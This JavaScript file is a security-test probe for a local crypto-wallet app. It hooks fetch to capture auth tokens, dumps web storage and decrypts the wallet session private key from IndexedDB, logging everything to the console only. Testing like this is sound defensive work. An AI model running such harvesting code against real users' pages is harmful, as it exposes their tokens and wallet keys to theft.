/*
 * ETHPS session probe — SECURITY TEST ONLY.
 *
 * Runs in the page's MAIN world on localhost:5173, i.e. it models an attacker that got a content
 * script onto your wallet page's origin. It demonstrates what such code can read:
 *   1. localStorage / sessionStorage keys (incl. the MCP bridge token).
 *   2. The X-Chat-Token / X-Bridge-Token headers, by hooking fetch.
 *   3. The automatic-payments session key in IndexedDB — including DECRYPTING it, to show the
 *      non-extractable AES-GCM wrap key does NOT keep the private key secret from page-origin code.
 *
 * It writes ONLY to the page console. It never sends anything anywhere. There is no network call.
 * The point of the test is not the secrecy of the key (it leaks); it is that the on-chain
 * delegation permission is what bounds the damage. Verify that separately by trying a transfer
 * that exceeds the granted limit.
 */
(() => {
  "use strict";

  const TAG = "%c[ETHPS-PROBE]";
  const CSS = "color:#fff;background:#b00020;padding:1px 4px;border-radius:3px;font-weight:bold";
  const log = (...a) => console.log(TAG, CSS, ...a);
  const warn = (...a) => console.warn(TAG, CSS, ...a);

  const tokens = new Map(); // header name -> set of values seen

  log("loaded. This is a local security test. Nothing is sent anywhere.");

  // --- 1. Hook fetch to capture auth headers (must run in MAIN world, before the app uses fetch). ---
  const WATCH = ["x-chat-token", "x-bridge-token", "x-reader-token", "authorization"];
  const noteHeader = (name, value) => {
    if (!value) return;
    const key = name.toLowerCase();
    if (!WATCH.includes(key)) return;
    let seen = tokens.get(key);
    if (!seen) tokens.set(key, (seen = new Set()));
    if (!seen.has(value)) {
      seen.add(value);
      warn(`captured request header ${name}:`, value);
    }
  };
  const realFetch = window.fetch;
  window.fetch = function (input, init) {
    try {
      const headers = new Headers((init && init.headers) || (input instanceof Request ? input.headers : undefined));
      headers.forEach((value, name) => noteHeader(name, value));
    } catch {
      // ignore: we never want to break the page
    }
    return realFetch.apply(this, arguments);
  };

  // --- 2. Dump web storage. ---
  const dumpStorage = () => {
    for (const [label, store] of [["localStorage", window.localStorage], ["sessionStorage", window.sessionStorage]]) {
      try {
        const entries = [];
        for (let i = 0; i < store.length; i++) {
          const k = store.key(i);
          entries.push([k, store.getItem(k)]);
        }
        log(`${label}: ${entries.length} key(s)`, Object.fromEntries(entries));
      } catch (e) {
        log(`${label}: blocked`, e);
      }
    }
  };

  // --- 3. Read the session-key IndexedDB and attempt to decrypt the private key. ---
  const openDb = (name) =>
    new Promise((resolve, reject) => {
      const req = indexedDB.open(name);
      req.onsuccess = () => resolve(req.result);
      req.onerror = () => reject(req.error);
      req.onupgradeneeded = () => reject(new Error("db did not exist (no session key stored yet)"));
    });

  const getAll = (db, storeName) =>
    new Promise((resolve, reject) => {
      const req = db.transaction(storeName, "readonly").objectStore(storeName).getAll();
      req.onsuccess = () => resolve(req.result);
      req.onerror = () => reject(req.error);
    });

  const probeSessionKeys = async () => {
    let db;
    try {
      db = await openDb("ethps-session-keys");
    } catch (e) {
      log("no session key in IndexedDB yet:", e.message || e, "\nGrant an automatic-payments permission, then run __ethpsProbe.sessionKeys() again.");
      return;
    }
    try {
      const records = await getAll(db, "keys");
      if (!records.length) return log("ethps-session-keys is empty.");
      warn(`read ${records.length} session-key record(s) straight out of IndexedDB:`);
      for (const r of records) {
        const extractable = r.wrapKey && r.wrapKey.extractable;
        log("record", { slot: r.slot, info: r.info, wrapKeyExtractable: extractable });
        try {
          const plain = await crypto.subtle.decrypt({ name: "AES-GCM", iv: r.iv }, r.wrapKey, r.ciphertext);
          const privateKey = new TextDecoder().decode(plain);
          warn("DECRYPTED session private key (non-extractable wrap key did NOT stop this):", privateKey);
          warn("-> for address", r.info && r.info.address, "account", r.info && r.info.account, "chain", r.info && r.info.chainId);
        } catch (e) {
          log("decrypt failed:", e);
        }
      }
      warn("Takeaway: secrecy of the session key does not hold against page-origin code. The on-chain permission limit is the real boundary — verify it by attempting an over-limit transfer with the leaked key.");
    } finally {
      db.close();
    }
  };

  const run = () => {
    dumpStorage();
    void probeSessionKeys();
  };

  // Expose a manual handle; re-run after you grant a permission or send a request.
  window.__ethpsProbe = { dumpStorage, sessionKeys: probeSessionKeys, tokens, run };

  if (document.readyState === "loading") window.addEventListener("DOMContentLoaded", () => setTimeout(run, 500));
  else setTimeout(run, 500);
})();
